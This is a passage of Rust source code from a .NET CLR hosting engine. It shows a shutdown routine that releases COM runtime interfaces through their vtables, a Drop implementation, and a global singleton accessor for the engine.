                let vtbl = *(self.runtime_host as *const *const usize);
                type ReleaseFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
                let release: ReleaseFn = std::mem::transmute(*vtbl.add(2));
                release(self.runtime_host);
                self.runtime_host = std::ptr::null_mut();
            }
            if !self.runtime_info.is_null() {
                let vtbl = *(self.runtime_info as *const *const usize);
                type ReleaseFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
                let release: ReleaseFn = std::mem::transmute(*vtbl.add(2));
                release(self.runtime_info);
                self.runtime_info = std::ptr::null_mut();
            }
            if !self.meta_host.is_null() {
                let vtbl = *(self.meta_host as *const *const usize);
                type ReleaseFn = unsafe extern "system" fn(*mut std::ffi::c_void) -> u32;
                let release: ReleaseFn = std::mem::transmute(*vtbl.add(2));
                release(self.meta_host);
                self.meta_host = std::ptr::null_mut();
            }
        }

        self.initialized = false;
        info!("[.NET] CLR runtime shut down");
    }
}

impl Drop for DotNetEngine {
    fn drop(&mut self) {
        self.shutdown();
    }
}

// 
// GLOBAL SINGLETON
// 

use once_cell::sync::Lazy;

/// Global .NET engine instance
pub static GLOBAL_DOTNET_ENGINE: Lazy<Arc<RwLock<DotNetEngine>>> = Lazy::new(|| {
    Arc::new(RwLock::new(DotNetEngine::new()))
});

/// Convenience accessor
pub fn dotnet_engine() -> Arc<RwLock<DotNetEngine>> {
    GLOBAL_DOTNET_ENGINE.clone()
}
